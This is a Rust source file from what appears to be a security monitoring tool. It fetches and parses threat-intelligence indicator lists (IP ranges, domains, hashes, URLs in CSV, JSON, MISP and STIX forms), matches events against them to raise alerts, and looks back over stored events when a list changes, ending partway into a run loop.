//! Addresses, domains and files that attackers are known to use. Lists come from the web or
//! from this disk, in the forms that are common: one per line, hosts files, CSV, JSON, MISP
//! and STIX. Every event is compared while it is read, and when a list has something new, what
//! was stored earlier is compared, too.
//!
//! A list is only as good as whoever writes it. So one that names half the internet or a
//! company that everybody uses is not believed in that.
use crate::config::{Config, ThreatList};
use crate::correlate::{on_hit, score, Crowd};
use crate::detect::Hit;
use crate::model::{is_external_ip, now_ms, Event, Level, CLASS_AUTH};
use crate::parse::{get_str, Parsers};
use crate::pipeline::Stats;
use crate::{search, store};
use anyhow::{ensure, Context, Result};
use rusqlite::{params, Connection, OptionalExtension, TransactionBehavior};
use serde::de::{DeserializeSeed, Deserializer, MapAccess, SeqAccess, Visitor};
use serde::{Deserialize, Serialize};
use serde_json::json;
use std::collections::BTreeMap;
use std::hash::{BuildHasher, RandomState};
use std::net::IpAddr;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicBool, Ordering::Relaxed};
use std::sync::{Arc, LazyLock};
use std::time::{Duration, Instant};

const HOUR: i64 = 3_600_000;
const DAY: i64 = 24 * HOUR;
/// Of one list, and of all lists together. Two million take 32 MB of memory.
const MOST_BYTES: u64 = 64 << 20;
const MOST: usize = 2_000_000;
/// A list that could not be fetched for this long is not used any more. Addresses change hands.
const GONE: i64 = 30 * DAY;
/// Alerts about the past from one look back.
const LOOKED_BACK: usize = 100;

/// Names that so much depends on that a list naming them is wrong. Names below them still count.
const COMMON: &[&str] = &[
    "google.com", "googleapis.com", "gstatic.com", "googleusercontent.com", "youtube.com", "microsoft.com", "windows.com", "windows.net", "windowsupdate.com", "office.com", "office365.com",
    "live.com", "outlook.com", "sharepoint.com", "microsoftonline.com", "azure.com", "azurewebsites.net", "azureedge.net", "apple.com", "icloud.com", "amazon.com", "amazonaws.com", "cloudfront.net",
    "cloudflare.com", "workers.dev", "pages.dev", "akamai.net", "akamaiedge.net", "fastly.net", "github.com", "githubusercontent.com", "github.io", "gitlab.com", "bitbucket.org", "facebook.com",
    "whatsapp.com", "whatsapp.net", "instagram.com", "twitter.com", "x.com", "linkedin.com", "wikipedia.org", "mozilla.org", "debian.org", "ubuntu.com", "redhat.com", "fedoraproject.org", "python.org",
    "pypi.org", "npmjs.org", "npmjs.com", "crates.io", "docker.com", "docker.io", "dropbox.com", "blogspot.com", "wordpress.com", "slack.com", "zoom.us", "telegram.org", "herokuapp.com", "netlify.app",
];
const RESOLVERS: &[&str] = &["8.8.8.8", "8.8.4.4", "1.1.1.1", "1.0.0.1", "9.9.9.9", "149.112.112.112", "208.67.222.222", "208.67.220.220", "2001:4860:4860::8888", "2606:4700:4700::1111"];

/// One entry of a list.
#[derive(Debug, PartialEq, Clone)]
enum One {
    Net(u128, u128),
    Domain(String),
    Hash(String),
    Url(String),
}
use One::*;

/// IPv4 addresses stand among the others the way IPv6 writes them.
fn number(ip: IpAddr) -> u128 {
    match ip {
        IpAddr::V4(v) => v.to_ipv6_mapped().into(),
        IpAddr::V6(v) => v.into(),
    }
}
fn net(s: &str) -> Option<One> {
    if let Some((a, b)) = s.split_once('-') {
        let (a, b) = (a.trim().parse::<IpAddr>().ok()?, b.trim().parse::<IpAddr>().ok()?);
        return (a.is_ipv4() == b.is_ipv4() && a <= b).then(|| Net(number(a), number(b)));
    }
    let (ip, bits) = s.split_once('/').map_or((s, None), |(a, b)| (a, Some(b)));
    let ip: IpAddr = ip.trim_matches(['[', ']']).parse().ok()?;
    let all = if ip.is_ipv4() { 32 } else { 128 };
    let bits: u32 = bits.map_or(Some(all), |b| b.trim().parse().ok()).filter(|b| *b <= all)?;
    let rest = 1u128.checked_shl(all - bits).map_or(u128::MAX, |x| x - 1);
    let first = number(ip) & !rest;
    Some(Net(first, first | rest))
}
fn domain(s: &str) -> Option<String> {
    let d = s.trim_start_matches("*.").trim_matches('.').to_ascii_lowercase();
    let good = |l: &str| !l.is_empty() && l.len() < 64 && l.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'-' || b == b'_');
    let (_, end) = d.rsplit_once('.')?;
    let named = end.len() > 1 && (end.bytes().all(|b| b.is_ascii_alphabetic()) || end.starts_with("xn--"));
    (d.len() < 254 && named && d.split('.').all(good)).then_some(d)
}
/// The same address can be written in many ways. Returns it in one, with the name in it.
fn url(s: &str) -> Option<(String, String)> {
    let (scheme, rest) = s.split_once("://")?;
    let rest = rest.split('#').next()?;
    let (host, path) = rest.find(['/', '?', '\\']).map_or((rest, ""), |i| rest.split_at(i));
    let host = host.rsplit('@').next()?.to_ascii_lowercase();
    let scheme = scheme.to_ascii_lowercase();
    let usual = match scheme.as_str() {
        "http" => ":80",
        "https" => ":443",
        "ftp" => ":21",
        _ => return None,
    };
    let host = host.strip_suffix(usual).unwrap_or(&host).trim_end_matches('.').to_string();
    let name = match host.strip_prefix('[') {
        Some(six) => six.split(']').next()?,
        None => host.split(':').next()?,
    };
    (!name.is_empty()).then(|| (format!("{scheme}://{host}{}", path.trim_end_matches('/')), name.to_string()))
}

/// Understands one entry, also in the form that keeps people from clicking on it.
fn one(s: &str) -> Option<One> {
    let mut s = s.trim_matches(|c: char| c.is_whitespace() || c == '"' || c == '\'').to_string();
    if s.is_empty() || s.len() > 4096 {
        return None;
    }
    if s.contains(['[', '(']) {
        s = s.replace("[.]", ".").replace("(.)", ".").replace("[:]", ":").replace("[://]", "://");
    }
    if s.contains("://") {
        let s = if s.get(..4).is_some_and(|x| x.eq_ignore_ascii_case("hxxp")) { format!("http{}", &s[4..]) } else { s };
        return url(&s).map(|u| Url(u.0));
    }
    if matches!(s.len(), 32 | 40 | 64) && s.bytes().all(|b| b.is_ascii_hexdigit()) {
        return Some(Hash(s.to_ascii_lowercase()));
    }
    // An address may bring its port along.
    let bare = match s.rsplit_once(':') {
        Some((h, p)) if !p.is_empty() && p.bytes().all(|b| b.is_ascii_digit()) && (!h.contains(':') || h.ends_with(']')) => h,
        _ => &s,
    };
    net(bare).or_else(|| domain(bare).map(Domain))
}

/// What a list may not say, however it came to it.
fn believable(o: &One, own: bool) -> bool {
    match o {
        Net(a, b) => {
            let ip = |n: u128| { let v = std::net::Ipv6Addr::from(n); v.to_ipv4_mapped().map_or(IpAddr::V6(v), IpAddr::V4) };
            let (first, last) = (ip(*a), ip(*b));
            let widest = if first.is_ipv4() { 1u128 << 24 } else { 1 << 112 };
            let special = |i: IpAddr| i.is_unspecified() || i.is_multicast() || !own && !is_external_ip(&i.to_string());
            b - a < widest && !special(first) && !special(last) && (own || !RESOLVERS.iter().any(|r| r.parse().is_ok_and(|r| (*a..=*b).contains(&number(r)))))
        }
        Domain(d) => {
            // Such as co.uk, where everybody can have a name.
            let shared = d.split_once('.').is_some_and(|(a, b)| b.len() == 2 && ["co", "com", "net", "org", "ac", "gov", "edu", "gob", "or", "ne"].contains(&a));
            !shared && (own || !COMMON.contains(&d.as_str()))
        }
        _ => true,
    }
}

/// Goes through JSON of any shape without keeping it, and hands over what entries need.
#[derive(Default)]
struct Leaf(BTreeMap<&'static str, String>);
/// The best comes first: a line of a list often also names where it was found.
const VALUES: &[&str] = &["cidr", "ioc_value", "indicator", "ioc", "ip_address", "ip", "dst_ip", "sha256_hash", "sha256", "sha1", "md5", "url", "domain", "hostname", "value"];
const OTHERS: &[&str] = &["type", "to_ids", "deleted", "pattern", "valid_until", "revoked", "source_name"];
struct Walk<'a> {
    out: &'a mut dyn FnMut(Leaf),
    /// Below how many lists or objects this stands.
    deep: usize,
}
impl<'de> DeserializeSeed<'de> for Walk<'_> {
    type Value = Option<String>;
    fn deserialize<D: Deserializer<'de>>(self, d: D) -> std::result::Result<Self::Value, D::Error> {
        d.deserialize_any(self)
    }
}
impl<'de> Visitor<'de> for Walk<'_> {
    type Value = Option<String>;
    fn expecting(&self, f: &mut std::fmt::Formatter) -> std::fmt::Result {
        f.write_str("JSON")
    }
    fn visit_str<E>(self, s: &str) -> std::result::Result<Self::Value, E> {
        Ok((s.len() <= 4096).then(|| s.to_string()))
    }
    fn visit_bool<E>(self, b: bool) -> std::result::Result<Self::Value, E> {
        Ok(Some(b.to_string()))
    }
    fn visit_i64<E>(self, _: i64) -> std::result::Result<Self::Value, E> {
        Ok(None)
    }
    fn visit_u64<E>(self, _: u64) -> std::result::Result<Self::Value, E> {
        Ok(None)
    }
    fn visit_f64<E>(self, _: f64) -> std::result::Result<Self::Value, E> {
        Ok(None)
    }
    fn visit_unit<E>(self) -> std::result::Result<Self::Value, E> {
        Ok(None)
    }
    fn visit_seq<A: SeqAccess<'de>>(self, mut a: A) -> std::result::Result<Self::Value, A::Error> {
        while let Some(v) = a.next_element_seed(Walk { out: &mut *self.out, deep: self.deep + 1 })? {
            // Only a list that is nothing but entries. Elsewhere such words are labels.
            if let Some(v) = v.filter(|_| self.deep == 0) {
                (self.out)(Leaf([("ioc", v)].into()));
            }
        }
        Ok(None)
    }
    fn visit_map<A: MapAccess<'de>>(self, mut a: A) -> std::result::Result<Self::Value, A::Error> {
        let mut leaf = Leaf::default();
        while let Some(k) = a.next_key::<std::borrow::Cow<str>>()? {
            let known = VALUES.iter().chain(OTHERS).find(|x| **x == k);
            if let (Some(v), Some(k)) = (a.next_value_seed(Walk { out: &mut *self.out, deep: self.deep + 1 })?, known) {
                leaf.0.insert(k, v);
            }
        }
        if !leaf.0.is_empty() {
            (self.out)(leaf);
        }
        Ok(None)
    }
}

/// The entries that one object means. MISP says what is meant for detection, STIX until when.
fn of_leaf(l: &Leaf, now: i64) -> Vec<One> {
    let get = |k: &str| l.0.get(k).map(String::as_str);
    let is = |k: &str, v: &str| get(k) == Some(v);
    if is("to_ids", "false") || is("deleted", "true") || is("revoked", "true") || get("source_name").is_some() {
        return vec![];
    }
    if get("valid_until").and_then(|t| chrono::DateTime::parse_from_rfc3339(t).ok()).is_some_and(|t| t.timestamp_millis() < now) {
        return vec![];
    }
    if let Some(p) = get("pattern") {
        // Only what stands for itself. Half of a pattern that needs both parts would be wrong.
        let odd = [" AND ", " NOT ", " FOLLOWEDBY ", "!=", " LIKE ", " MATCHES ", " ISSUPERSET ", "<", ">"];
        if odd.iter().any(|o| p.contains(o)) {
            return vec![];
        }
        let words: Vec<&str> = p.split('\'').collect();
        let known = ["ipv4-addr:value", "ipv6-addr:value", "domain-name:value", "url:value", "file:hashes"];
        // file:hashes.'SHA-256' = 'value' has a name in quotes, too.
        return (1..words.len()).step_by(2).filter(|i| words[i - 1].contains('=') || words[i - 1].contains("ISSUBSET"))
            .filter(|i| known.iter().any(|k| words[i - 1].contains(k) || *i > 2 && words[i - 3].ends_with("file:hashes.") && *k == "file:hashes"))
            .filter_map(|i| one(words[i])).collect();
    }
    let kind = get("type").unwrap_or("");
    if get("to_ids").is_some() {
        let v = get("value").unwrap_or("");
        let v = if kind.starts_with("filename|") || kind == "malware-sample" { v.split('|').nth(1).unwrap_or("") } else { v.split('|').next().unwrap_or("") };
        let used = ["ip-", "domain", "hostname", "url", "md5", "sha1", "sha256", "filename|", "malware-sample"];
        return if used.iter().any(|u| kind.starts_with(u)) { one(v).into_iter().collect() } else { vec![] };
    }
    VALUES.iter().filter_map(|k| get(k)).find_map(one).into_iter().collect()
}

/// Splits a line of CSV. Quotes keep a comma from ending a field.
fn fields(line: &str, sep: char) -> Vec<String> {
    let (mut all, mut now, mut quoted) = (vec![], String::new(), false);
    for c in line.chars() {
        match c {
            '"' => quoted = !quoted,
            c if c == sep && !quoted => all.push(std::mem::take(&mut now)),
            c => now.push(c),
        }
    }
    all.push(now);
    all
}

/// Reads a list in any of the known forms.
const NOT_READ: &str = "Nothing in it can be used. It may be an index of other files, or 'column' may be wrong";
/// Some lists are empty at times and hold only their heading. This tells them from those
/// that are not understood.
fn says_something(data: &[u8]) -> bool {
    match data.iter().find(|b| !b.is_ascii_whitespace()) {
        Some(b'{' | b'[') => data.len() > 1000,
        _ => data.split(|b| *b == b'\n').filter(|l| l.first().is_some_and(|c| !c.is_ascii_whitespace() && !b"#;!<".contains(c))).take(4).count() > 3,
    }
}
fn read_list(data: &[u8], column: usize, now: i64, each: &mut dyn FnMut(One)) -> Result<()> {
    let data = data.strip_prefix(b"\xef\xbb\xbf").unwrap_or(data);
    let start = data.iter().position(|b| !b.is_ascii_whitespace()).unwrap_or(data.len());
    if data[start..].starts_with(b"{") || data[start..].starts_with(b"[{") || data[start..].starts_with(b"[\n") || data[start..].starts_with(b"[ ") || data[start..].starts_with(b"[\"") {
        let mut out = |l: Leaf| of_leaf(&l, now).into_iter().for_each(&mut *each);
        // One document, or one on each line.
        let mut de = serde_json::Deserializer::from_slice(&data[start..]);
        while de.end().is_err() {
            Walk { out: &mut out, deep: 0 }.deserialize(&mut de).context("the JSON in it is broken")?;
        }
        return Ok(());
    }
    for line in data.split(|b| *b == b'\n') {
        let line = String::from_utf8_lossy(line);
        let line = line.trim();
        if line.is_empty() || line.len() > 65_536 || line.starts_with(['#', ';', '!', '<']) || line.starts_with("//") {
            continue;
        }
        // A hosts file sends bad names nowhere.
        let mut words = line.split([' ', '\t']).filter(|w| !w.is_empty());
        if let Some("0.0.0.0" | "127.0.0.1" | "::1" | "::") = words.next() {
            words.next().and_then(one).into_iter().for_each(&mut *each);
            continue;
        }
        let sep = [',', ';', '\t', '|'].into_iter().find(|s| line.contains(*s) && (line.contains('"') || *s != ';')).filter(|_| !line.contains("://") || line.contains('"') || column > 0);
        if let Some(sep) = sep {
            let all = fields(line, sep);
            let found = if column > 0 { all.get(column - 1).and_then(|f| one(f)) } else { all.iter().find_map(|f| one(f)) };
            found.into_iter().for_each(&mut *each);
            continue;
        }
        line.split([' ', '\t', ';']).find(|w| !w.is_empty()).and_then(one).into_iter().for_each(&mut *each);
    }
    Ok(())
}

/// All lists, made for being asked fifty thousand times a second.
#[derive(Default)]
pub struct Threats {
    nets: Vec<(u128, u128, u16)>,
    /// Domains, files and web addresses: 112 bits of a fingerprint and the number of the list.
    words: Vec<u128>,
    names: Vec<(String, Level)>,
    urls: bool,
    /// What never raises an alert here, although it may stand below or inside something listed.
    fine: Vec<One>,
}
const LIST: u128 = 0xffff;
fn mark(kind: u8, value: &str) -> u128 {
    // Chosen at each start, so that nobody can make a name that looks like another one.
    static SALT: LazyLock<(RandomState, RandomState)> = LazyLock::new(Default::default);
    (u128::from(SALT.0.hash_one((kind, value))) << 64 | u128::from(SALT.1.hash_one((kind, value)))) & !LIST
}

impl Threats {
    pub fn is_empty(&self) -> bool {
        self.nets.is_empty() && self.words.is_empty()
    }
    pub fn len(&self) -> usize {
        self.nets.len() + self.words.len()
    }
    fn add(&mut self, o: &One, list: u16) {
        match o {
            Net(a, b) => self.nets.push((*a, *b, list)),
            Domain(d) => self.words.push(mark(1, d) | u128::from(list)),
            Hash(h) => self.words.push(mark(2, h) | u128::from(list)),
            Url(u) => {
                self.urls = true;
                self.words.push(mark(3, u) | u128::from(list));
            }
        }
    }
    fn finish(mut self) -> Self {
        self.words.sort_unstable();
        self.words.dedup_by_key(|w| *w & !LIST);
        self.words.shrink_to_fit();
        self.nets.sort_unstable();
        // Overlapping networks become one, or the search would miss the wider one.
        let mut nets: Vec<(u128, u128, u16)> = Vec::with_capacity(self.nets.len());
        for n in self.nets {
            match nets.last_mut().filter(|l| n.0 <= l.1) {
                Some(l) => l.1 = l.1.max(n.1),
                None => nets.push(n),
            }
        }
        self.nets = nets;
        self
    }

    /// Asked only about what stands on a list, so this may take its time.
    fn is_fine(&self, o: &One) -> bool {
        self.fine.iter().any(|f| match (f, o) {
            (Net(a, b), Net(c, d)) => a <= c && d <= b,
            (Domain(a), Domain(b)) => a == b || b.strip_suffix(a.as_str()).is_some_and(|r| r.ends_with('.')),
            _ => f == o,
        })
    }
    fn ip(&self, ip: &str) -> Option<u16> {
        if self.nets.is_empty() {
            return None;
        }
        let n = number(ip.trim().parse().ok()?);
        let at = self.nets.partition_point(|x| x.0 <= n).checked_sub(1)?;
        Some(self.nets[at]).filter(|x| n <= x.1 && !self.is_fine(&Net(n, n))).map(|x| x.2)
    }
    fn word(&self, kind: u8, value: &str) -> Option<u16> {
        let m = mark(kind, value);
        self.words.get(self.words.partition_point(|w| *w < m)).filter(|w| **w & !LIST == m).map(|w| (w & LIST) as u16)
    }
    /// A name is also bad when one above it is.
    fn domain(&self, name: &str) -> Option<u16> {
        if self.words.is_empty() {
            return None;
        }
        let name = name.trim_end_matches('.').to_ascii_lowercase();
        let mut rest = &name[..];
        while rest.contains('.') {
            if let Some(l) = self.word(1, rest) {
                return (!self.is_fine(&Domain(name.clone()))).then_some(l);
            }
            rest = rest.split_once('.')?.1;
        }
        None
    }
    fn hash(&self, h: &str) -> Option<u16> {
        // Sysmon writes several: SHA256=…,MD5=…
        h.split(',').take(8).find_map(|h| self.word(2, &h.rsplit('=').next()?.trim().to_ascii_lowercase()))
    }
    fn url(&self, u: &str) -> Option<u16> {
        let (u, name) = url(u)?;
        let host = net(&name).or_else(|| Some(Domain(name.clone())))?;
        self.word(3, &u).filter(|_| self.urls && !self.is_fine(&host)).or_else(|| self.ip(&name).filter(|_| is_external_ip(&name))).or_else(|| self.domain(&name))
    }

    /// The name of the list that something stands on.
    pub fn look_up(&self, value: &str) -> Option<&str> {
        let list = match one(value)? {
            Net(..) => self.ip(value),
            Domain(d) => self.domain(&d),
            Hash(h) => self.word(2, &h),
            Url(_) => self.url(value),
        };
        list.map(|l| self.names[usize::from(l)].0.as_str())
    }

    /// Compares one event. At most one alert comes out, the one that says most. Somebody bad who
    /// only knocks from outside is no news: that happens all day.
    pub fn check(&self, ev: &Event) -> Option<Hit> {
        if self.is_empty() {
            return None;
        }
        let signed_in = ev.class_uid == CLASS_AUTH && ev.outcome.as_deref() == Some("success");
        let outside = |ip: &&str| is_external_ip(ip);
        let script = get_str(&ev.fields, "ScriptBlockText");
        let typed = || [ev.cmdline.as_deref(), script.as_deref()].into_iter().flatten().flat_map(links).find_map(|u| self.url(u));
        let asked = || {
            let (host, path) = (get_str(&ev.fields, "http.hostname")?, get_str(&ev.fields, "http.url")?);
            self.urls.then(|| self.url(&if path.contains("://") { path } else { format!("http://{host}{path}") }))?
        };
        let (list, title, tags): (u16, _, [&str; 2]) = if let Some(l) = ev.hash.as_deref().and_then(|h| self.hash(h)) {
            (l, "Known Malicious File", ["attack.execution", "attack.t1204"])
        } else if let Some(l) = ev.domain.as_deref().and_then(|d| self.domain(d)).or_else(|| ev.dst_ip.as_deref().filter(outside).and_then(|i| self.ip(i))).or_else(asked).or_else(typed) {
            (l, "Contact With A Known Malicious Address", ["attack.command-and-control", "attack.t1071"])
        } else {
            let l = ev.src_ip.as_deref().filter(|_| signed_in).filter(outside).and_then(|i| self.ip(i))?;
            (l, "Sign-In From A Known Malicious Address", ["attack.initial-access", "attack.t1078"])
        };
        let (name, level) = &self.names[usize::from(list)];
        // Something here still tried, but got nowhere.
        let stopped = !signed_in && matches!(ev.outcome.as_deref(), Some("failure" | "blocked" | "denied"));
        Some(Hit {
            rule_id: format!("threat:{name}"),
            title: format!("{title} (list {name})"),
            author: String::new(),
            level: if stopped { (*level).min(Level::Medium) } else { *level },
            tags: tags.map(String::from).to_vec(),
            group: vec![],
            evidence: vec![ev.id.clone()],
        })
    }
}

/// Web addresses in a command.
fn links(text: &str) -> impl Iterator<Item = &str> {
    text.match_indices("://").take(20).map(|(i, _)| {
        let start = text[..i].rfind(|c: char| !c.is_ascii_alphabetic()).map_or(0, |p| p + text[p..].chars().next().map_or(1, char::len_utf8));
        let end = text[i + 3..].find(|c: char| c.is_whitespace() || matches!(c, '\'' | '"' | '`' | ')' | ';' | '|' | '<' | '>' | ',')).map_or(text.len(), |e| i + 3 + e);
        &text[start..end]
    })
}

/// What is known about one list between two starts.
#[derive(Serialize, Deserialize, Default, Clone)]
struct State {
    from: String,
    tag: String,
    tried: i64,
    good: i64,
    changed: i64,
    entries: usize,
    /// Entries that were not believed.
    doubted: usize,
    problem: String,
}

pub struct Keeper {
    cfg: Config,
    http: ureq::Agent,
    db: Connection,
    parsers: Parsers,
    stats: Arc<Stats>,
    dir: PathBuf,
    state: BTreeMap<String, State>,
    warned: i64,
}

impl Keeper {
    /// Reads what was fetched before, so that nothing passes unseen after a start.
    pub fn open(cfg: Config, stats: Arc<Stats>) -> Result<Self> {
        let dir = cfg.data_dir.join("threats");
        std::fs::create_dir_all(&dir).with_context(|| format!("creating {}", dir.display()))?;
        let state: BTreeMap<String, State> = std::fs::read(dir.join("state.json")).ok().and_then(|t| serde_json::from_slice(&t).ok()).unwrap_or_default();
        let mut k = Self {
            http: crate::notify::client(cfg.threats.ca_file.as_deref(), Duration::from_secs(300), 3)?,
            db: store::open(&cfg.data_dir)?, parsers: Parsers::load(&cfg.parsers_dir)?, stats, dir, state, cfg, warned: 0,
        };
        // Whatever is no longer in the settings is forgotten, and a list with another address begins anew.
        let marks: BTreeMap<String, String> = k.cfg.threats.lists.iter().map(|l| (l.name.clone(), crate::model::sha256_hex(&[&l.from]))).collect();
        for name in k.state.iter().filter(|(n, s)| marks.get(*n) != Some(&s.from)).map(|x| x.0.clone()).collect::<Vec<_>>() {
            let _ = std::fs::remove_file(k.file(&name));
            k.state.remove(&name);
        }
        for (n, from) in marks {
            k.state.entry(n).or_insert(State { from, ..Default::default() });
        }
        let all = k.build(now_ms());
        k.publish(all);
        Ok(k)
    }

    fn file(&self, name: &str) -> PathBuf {
        self.dir.join(format!("{}.list", &crate::model::sha256_hex(&[name])[..16]))
    }

    /// Reads all lists again. One that is broken does not keep the others away.
    fn build(&mut self, now: i64) -> Threats {
        let mut all = Threats { fine: self.cfg.threats.ignore.iter().filter_map(|i| one(i)).collect(), ..Default::default() };
        for (n, l) in self.cfg.threats.lists.iter().enumerate() {
            all.names.push((l.name.clone(), Level::parse(&l.level)));
            let file = self.file(&l.name);
            let Some(s) = self.state.get_mut(&l.name).filter(|s| s.good > 0) else { continue };
            if now - s.good > GONE {
                (s.entries, s.problem) = (0, "It is too old to be used. ".to_string() + s.problem.trim_start_matches("It is too old to be used. "));
                continue;
            }
            (s.entries, s.doubted) = (0, 0);
            let (own, room) = (!web(l), MOST.saturating_sub(all.len()));
            let (mut full, mut known) = (false, 0);
            let read = std::fs::read(&file).map_err(anyhow::Error::from).and_then(|d| { full = says_something(&d); read_list(&d, l.column, now, &mut |o| {
                known += 1;
                if all.is_fine(&o) {
                } else if !believable(&o, own) {
                    s.doubted += 1;
                } else if s.entries < room {
                    s.entries += 1;
                    all.add(&o, n as u16);
                } else {
                    s.problem = format!("Only {room} entries of it are used. All lists together may have {MOST}.");
                }
            }) });
            if let Err(e) = read {
                s.problem = format!("{e:#}");
            } else if full && known == 0 {
                s.problem = NOT_READ.into();
            } else if s.problem == NOT_READ {
                s.problem.clear();
            }
        }
        all.finish()
    }

    fn publish(&self, t: Threats) -> Arc<Threats> {
        let new = Arc::new(t);
        self.show();
        std::mem::replace(&mut *self.stats.threats.write().unwrap_or_else(|p| p.into_inner()), new)
    }
    /// For the console. The address stays out of it, because it may hold a key.
    fn show(&self) {
        let list = self.cfg.threats.lists.iter().map(|l| {
            let s = &self.state[&l.name];
            json!({"name": l.name, "level": l.level, "web": web(l), "good": s.good, "changed": s.changed, "entries": s.entries, "doubted": s.doubted, "problem": s.problem})
        }).collect();
        *self.stats.threat_lists.lock().unwrap_or_else(|p| p.into_inner()) = list;
    }

    /// Fetches one list if it changed. True when there is something new.
    fn get(&self, l: &ThreatList, tag: &str, now: i64) -> Result<Option<String>> {
        let (part, file) = (self.dir.join("part"), self.file(&l.name));
        let new = if web(l) {
            let key = l.key_file.as_ref().map(|f| std::fs::read_to_string(f).with_context(|| format!("reading {}", f.display()))).transpose()?;
            let key = key.as_deref().unwrap_or("").trim();
            let address = l.from.replace("{key}", key);
            let extra = l.key_header.as_deref().map(|h| (h, key));
            // The address or the key may stand in what went wrong.
            let clean = |e: anyhow::Error| { let t = format!("{e:#}").replace(&address, "its address"); anyhow::anyhow!("{}", if key.is_empty() { t } else { t.replace(key, "<key>") }) };
            match crate::vulns::fetch(&self.http, &address, tag, &part, MOST_BYTES, extra).map_err(clean)? {
                Some(t) => t,
                None => return Ok(None),
            }
        } else {
            let m = std::fs::metadata(&l.from).with_context(|| format!("reading {}", l.from))?;
            ensure!(m.len() <= MOST_BYTES, "it is larger than {} MB", MOST_BYTES >> 20);
            let new = format!("{}-{:?}", m.len(), m.modified().ok());
            if new == tag {
                return Ok(None);
            }
            std::fs::copy(&l.from, &part)?;
            new
        };
        // An error page or an empty answer must not take the place of a good list.
        let mut n = 0;
        read_list(&std::fs::read(&part)?, l.column, now, &mut |_| n += 1)?;
        ensure!(n > 0 || !web(l), "nothing in it could be understood");
        std::fs::rename(&part, &file)?;
        Ok(Some(new))
    }

    /// Fetches what is due, and compares the past with what is new.
    pub fn step(&mut self, now: i64, stop: &AtomicBool) -> Result<()> {
        let (every, mut fresh, mut tried) = (self.cfg.threats.every_hours.clamp(1, 24 * 7) * HOUR, false, false);
        for l in self.cfg.threats.lists.clone() {
            if stop.load(Relaxed) {
                return Ok(());
            }
            let s = self.state[&l.name].clone();
            // A file here costs nothing to look at. After a failure, once an hour.
            if web(&l) && ((0..every).contains(&(now - s.good)) || (0..HOUR).contains(&(now - s.tried)) && s.tried > s.good) {
                continue;
            }
            let got = self.get(&l, &s.tag, now);
            let _ = std::fs::remove_file(self.dir.join("part"));
            let s = self.state.get_mut(&l.name).context("a list without a name")?;
            tried |= web(&l) || !matches!(got, Ok(None)) || !s.problem.is_empty();
            s.tried = now;
            match got {
                Ok(new) => {
                    (s.good, s.problem) = (now, String::new());
                    if let Some(tag) = new {
                        (s.tag, s.changed, fresh) = (tag, now, true);
                    }
                }
                Err(e) => {
                    let text = crate::respond::clean(&format!("{e:#}"), 300);
                    if text != s.problem {
                        eprintln!("the threat list '{}' could not be had: {text}", l.name);
                    }
                    s.problem = text;
                    if s.good > 0 && now - s.good > 3 * DAY && now - self.warned > 7 * DAY {
                        self.warned = now;
                        self.stats.trouble(format!("The threat list '{}' is more than three days old, because it could not be fetched: {}", l.name, s.problem));
                    }
                }
            }
        }
        if fresh {
            let new = self.build(now);
            let old = self.publish(new);
            let n = self.look_back(&old, now, stop)?;
            if n > 0 {
                println!("{n} earlier events match what is new in the threat lists");
            }
        }
        if tried {
            self.show();
            let tmp = self.dir.join("state.new");
            std::fs::write(&tmp, serde_json::to_vec(&self.state)?)?;
            std::fs::rename(&tmp, self.dir.join("state.json"))?;
        }
        Ok(())
    }

    /// An address often becomes known days after it was used. Asks for each address, name and
    /// file that was seen, not for each entry of the lists: there are far fewer of those.
    fn look_back(&mut self, old: &Threats, now: i64, stop: &AtomicBool) -> Result<usize> {
        let (new, days) = (self.stats.threats(), self.cfg.threats.look_back_days);
        if days <= 0 || new.is_empty() {
            return Ok(0);
        }
        let (since, began, mut done) = (now - days * DAY, Instant::now(), 0);
        let tenants: Vec<(i64, String)> = self.db.prepare("SELECT id,name FROM tenants")?.query_map([], |r| Ok((r.get(0)?, r.get(1)?)))?.collect::<rusqlite::Result<_>>()?;
        for (tid, tenant) in tenants {
            let mut ids: Vec<String> = Vec::new();
            for (column, more) in [("dst_ip", ""), ("src_ip", " AND class_uid=3002 AND outcome='success'")] {
                // Jumps from one address to the next instead of reading every event.
                let mut next = self.db.prepare(&format!("SELECT {column} FROM events WHERE tid=?1 AND {column} IS NOT NULL AND {column}>?2 ORDER BY {column} LIMIT 1"))?;
                let mut where_ = self.db.prepare(&format!("SELECT block,idx,MAX(time) FROM events WHERE tid=?1 AND {column}=?2 AND time>=?3{more} GROUP BY COALESCE(host,src_ip) LIMIT 20"))?;
                let mut at = String::new();
                while let Some(ip) = next.query_row(params![tid, at], |r| r.get::<_, String>(0)).optional()? {
                    if new.ip(&ip).is_some() && old.ip(&ip).is_none() && is_external_ip(&ip) {
                        for r in where_.query_map(params![tid, ip, since], |r| Ok(format!("{}-{}", r.get::<_, i64>(0)?, r.get::<_, i64>(1)?)))? {
                            ids.push(r?);
                        }
                    }
                    at = ip;
                    if stop.load(Relaxed) || began.elapsed() > Duration::from_secs(120) {
                        break;
                    }
                }
            }
            let mut seen = Vec::new();
            if !new.words.is_empty() {
                let mut st = self.db.prepare("SELECT kind,value,host FROM sightings WHERE tid=?1 AND kind IN ('domain','hash') AND last>=?2")?;
                let mut rows = st.query([tid, since])?;
                while let Some(r) = rows.next()? {
                    let (kind, value) = (r.get_ref(0)?.as_str()?, r.get_ref(1)?.as_str()?);
                    let hit = |t: &Threats| if kind == "hash" { t.hash(value) } else { t.domain(value) }.is_some();
                    if hit(&new) && !hit(old) && seen.len() < LOOKED_BACK && !value.contains('"') {
                        let machine: String = r.get(2)?;
                        seen.push(format!("{kind}:\"{value}\" {}:\"{machine}\"", if machine.parse::<IpAddr>().is_ok() { "ip" } else { "host" }));
                    }
                }
            }
            for q in seen {
                let limits = search::Limits { from: since, to: now + DAY, before: None, rows: 1, time: Duration::from_secs(5) };
                ids.extend(search::run(&self.db, &self.parsers, &tenant, &search::Query::parse(&q)?, &limits)?.events.into_iter().map(|e| e.id));
            }
            ids.truncate(LOOKED_BACK);
            for ev in store::events_by_id(&self.db, &self.parsers, &tenant, &ids)? {
                let Some(hit) = new.check(&ev) else { continue };
                let mut crowd = Crowd::default();
                crowd.next("threats", now);
                let tx = self.db.transaction_with_behavior(TransactionBehavior::Immediate)?;
                if crate::work::hidden(&tx, &ev, &hit)? {
                    tx.commit()?;
                    continue;
                }
                let id = on_hit(&tx, &self.cfg.correlation, self.cfg.triage.settle_secs * 1000, &ev, &hit, &mut crowd)?;
                score(&tx, id)?;
                tx.commit()?;
                done += 1;
            }
        }
        Ok(done)
    }

    pub fn run(mut self, stop: Arc<AtomicBool>) {
        while !stop.load(Relaxed) {
